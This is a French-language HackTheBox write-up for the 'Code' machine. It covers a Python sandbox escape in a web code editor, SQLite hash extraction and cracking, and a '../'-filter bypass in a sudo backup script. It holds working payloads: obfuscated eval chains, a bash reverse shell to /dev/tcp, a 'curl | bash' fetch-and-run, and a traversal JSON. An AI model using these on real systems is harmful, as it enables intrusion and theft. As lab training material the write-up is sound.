---
description: >-
  Code HackTheBox Easy Linux machine writeup covering SSTI Exploit – Python Code Editor, SQLite Database Extraction & Hash Cracking, backy.sh Bypass via Path Manipulation [privilege escalation], and Tar Archive Extraction from Root Directory, with practical commands, foothold analysis, and privilege escalation notes.
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Code HackTheBox Writeup
{% embed url="https://app.hackthebox.com/machines/653" %}

{% hint style="warning" %}
**Skills:**

* SSTI Exploit – Python Code Editor
* SQLite Database Extraction & Hash Cracking
* backy.sh Bypass via Path Manipulation \[Privilege Escalation]
* Tar Archive Extraction from Root Directory
{% endhint %}

## Reconnaissance

**Création de l'espace de travail :**

Nous établirons notre espace de travail en créant trois dossiers pour stocker les contenus importants, les exploits et les résultats de la reconnaissance à l'aide de Nmap.

<figure><img src="../../../.gitbook/assets/image (3002).png" alt="" width="563"><figcaption></figcaption></figure>

**Vérification de la Connectivité VPN**

Vérification de la connexion VPN pour assurer une communication stable avec la machine cible.

<figure><img src="../../../.gitbook/assets/image (3003).png" alt="" width="563"><figcaption></figcaption></figure>

**Recherche des ports ouverts avec Nmap :**

Exploration des ports ouverts et exportation dans le fichier "allPorts" dans le répertoire Nmap:

```bash
nmap -p- --open -sS -n -Pn -vvv --min-rate 5000 10.10.11.62 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (3004).png" alt=""><figcaption></figcaption></figure>

**Analyse des ports ouverts avec extractPorts:**

Utilisation de la fonction extractPorts pour afficher de manière synthétique les ports ouverts et les copier dans le clipboard (22,5000)

```bash
nmap -sCV -p22,5000 10.10.11.62 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (3005).png" alt=""><figcaption></figcaption></figure>

## Exploitation SSTI – Python Code Editor

<figure><img src="../../../.gitbook/assets/image (3006).png" alt=""><figcaption></figcaption></figure>

Un éditeur de code Python est découvert sur le port 5000. Lors de tentatives d’injection classiques (`import os`, `exec`, etc.), des erreurs sont générées.

<figure><img src="../../../.gitbook/assets/image (3007).png" alt=""><figcaption></figcaption></figure>

Pour contourner les restrictions, on utilise une boucle pour identifier une classe permettant l'accès aux fonctions intégrées (`__builtins__`) :

```python
for i in range(500):
    try:
        x = ''.__class__.__bases__[0].__subclasses__()[i].__init__.__globals__['__buil'+'tins__']
        if 'ev'+'al' in x:
            print(i)
    except Exception as e:
        continue
```

> Cette boucle Python tente d'exploiter une injection de template côté serveur (SSTI) en cherchant parmi les sous-classes des objets de base de Python (`object`) une qui donne accès à l’environnement global (`__globals__`) de sa méthode `__init__`. À chaque itération, elle tente de récupérer le dictionnaire des fonctions intégrées (`__builtins__`) en reconstruisant son nom pour éviter d’être détecté Easyment. Si l’objet obtenu contient la fonction `eval` (très dangereuse car elle permet d’exécuter du code arbitraire), alors l’indice de la classe est affiché. Ce code est souvent utilisé pour localiser une classe qui permet d’accéder à des fonctions critiques comme `eval`, `exec`, `open`, etc., dans le but d’en abuser.

<figure><img src="../../../.gitbook/assets/image (3008).png" alt=""><figcaption></figcaption></figure>

### Lecture de `/etc/passwd`

Une fois l’objet contenant `eval` identifié, nous exécutons :

{% code overflow="wrap" %}
```python
print(''.__class__.__bases__[0].__subclasses__()[80].__init__.__globals__['__buil'+'tins__']['ev'+'al']('__imp'+'ort__("o'+'s").po'+'pen("cat /etc/passwd").re'+'ad()'))
```
{% endcode %}

Cela révèle deux utilisateurs : `martin` et `production`.

<figure><img src="../../../.gitbook/assets/image (3009).png" alt=""><figcaption></figcaption></figure>

### **Reverse Shell**

#### Mise en écoute sur le port 443 :

```bash
nc -nvlp 443
```

#### Script de reverse shell :

Création d’un fichier `index.html` contenant :

{% code overflow="wrap" %}
```bash
#!/bin/bash 
bash -i >& /dev/tcp/10.10.14.90/443 0>&1
```
{% endcode %}

Lancement d’un serveur web :

```bash
python3 -m http.server 80
```

Injection du payload :

{% code overflow="wrap" %}
```bash
print(''.__class__.__bases__[0].__subclasses__()[80].__init__.__globals__['__buil'+'tins__']['ev'+'al']('__imp'+'ort__("o'+'s").po'+'pen("curl http://10.10.14.90 | bash").re'+'ad()'))
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (3010).png" alt=""><figcaption></figcaption></figure>

#### Traitement du terminal :

```bash
script /dev/null -c bash
#contrôle Z

stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 44 columns 184
```

### Flag user.txt :)

<figure><img src="../../../.gitbook/assets/image (3012).png" alt="" width="563"><figcaption></figcaption></figure>

## Privilege Escalation

### Accès SSH avec l'utilisateur `martin`

<figure><img src="../../../.gitbook/assets/image (535).png" alt=""><figcaption></figcaption></figure>

Nous découvrons un fichier `database.db`. Une inspection via SQLite nous révèle deux utilisateurs (`development`, `martin`) avec des hashs de mots de passe.

```sql
sqlite3 database.db
```

<table><thead><tr><th width="374">Users</th><th>hashs</th></tr></thead><tbody><tr><td>development</td><td>759b74ce43947f5f4c91aeddc3e5bad3</td></tr><tr><td>martin</td><td>3de6f30c4a09c27fc71932bfc68474be</td></tr></tbody></table>

<figure><img src="../../../.gitbook/assets/image (534).png" alt=""><figcaption></figcaption></figure>

Crack des mots de passe avec [CrackStation](https://crackstation.net), puis connexion :

{% embed url="https://crackstation.net/" %}

<table><thead><tr><th width="374">Users</th><th>hashs</th></tr></thead><tbody><tr><td>development</td><td>development</td></tr><tr><td>martin</td><td>nafeelswordsmaster</td></tr></tbody></table>

<figure><img src="../../../.gitbook/assets/image (536).png" alt=""><figcaption></figcaption></figure>

```bash
ssh martin@10.10.11.62
```

<figure><img src="../../../.gitbook/assets/image (537).png" alt=""><figcaption></figcaption></figure>

### Sudo - backy.sh (script)

Nous apprenons que `martin` peut exécuter `/usr/bin/backy.sh` en tant que root.

```bash
sudo -l
```

<figure><img src="../../../.gitbook/assets/image (538).png" alt=""><figcaption></figcaption></figure>

**Le script vérifie :**

* Que le fichier JSON donné existe,
* Que chaque chemin dans `directories_to_archive` est sous `/var/` ou `/home/`,
* Supprime les séquences `../` via `jq`.

```bash
#!/bin/bash

if [[ $# -ne 1 ]]; then
    /usr/bin/echo "Usage: $0 <task.json>"
    exit 1
fi

json_file="$1"

if [[ ! -f "$json_file" ]]; then
    /usr/bin/echo "Error: File '$json_file' not found."
    exit 1
fi

allowed_paths=("/var/" "/home/")

updated_json=$(/usr/bin/jq '.directories_to_archive |= map(gsub("\\.\\./"; ""))' "$json_file")

/usr/bin/echo "$updated_json" > "$json_file"

directories_to_archive=$(/usr/bin/echo "$updated_json" | /usr/bin/jq -r '.directories_to_archive[]')

is_allowed_path() {
    local path="$1"
    for allowed_path in "${allowed_paths[@]}"; do
        if [[ "$path" == $allowed_path* ]]; then
            return 0
        fi
    done
    return 1
}

for dir in $directories_to_archive; do
    if ! is_allowed_path "$dir"; then
        /usr/bin/echo "Error: $dir is not allowed. Only directories under /var/ and /home/ are allowed."
        exit 1
    fi
done

/usr/bin/backy "$json_file"
```

**Contournement :**

On configure un fichier `pwned.json` :

```json
{
  "directories_to_archive": [
    "/home/....//....//./root/"
  ],
  "destination": "/home/martin/pwned"
}
```

Exécution :

```bash
sudo /usr/bin/backy.sh pwned.json
```

<figure><img src="../../../.gitbook/assets/image (541).png" alt=""><figcaption></figcaption></figure>

Décompression :

```bash
tar -xf code_home_.._.._._root_2025_April.tar.bz2
```

### Flag root.txt :)

<figure><img src="../../../.gitbook/assets/image (542).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (543).png" alt="" width="409"><figcaption></figcaption></figure>
